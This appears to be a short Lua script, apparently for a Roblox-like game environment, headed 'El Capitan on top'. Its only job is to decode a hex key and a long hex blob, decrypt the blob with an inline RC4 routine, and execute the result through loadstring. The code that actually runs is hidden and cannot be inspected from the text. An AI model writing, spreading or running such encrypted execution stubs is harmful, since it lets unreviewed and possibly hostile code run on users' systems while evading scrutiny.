--[[ ⚓ El Capitan on top ]]
local k="5d9280b091800cd6929cbcb8e6e666ee28d3411e6274f213f73937bf75df1320"
local d="0c9bc2211b71d19514cb162e9413412f8202cfbac55b2984c92aca6952eeb6f188c0e2c39b9eef173b4acd56018c881a896f43eb2da3f5fcca5719c3248aabbb10be2392cfef0bacb10c4e7d86a7cdaad14209723ba52b39828af37ed0c7b63f1f190511e615df6ef2152e89b99088b054f3bfab28130fbdf04dda13a58084cde6c2ee0860a00e79578d2140141439c5b96239fbb4cf205507c4ec05d65cdef9ae818a7266039360f7d305261649de611077e0637722e57a9429f52e304c04de9f8fac90a955df784e8d9a26a1d177af0513d33e837ab8adcfa44ac0156648836bdf25f160cd5ede23a2f757397d33355cc001d065a72ecc298c7a6eb77bfed35b8bbed83be9d5f25191e0308a9106c7f79718dece832df85e2f1a2226ea2410a1bea9bce6c1015e045bd459ef90c29b04bed4fb"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
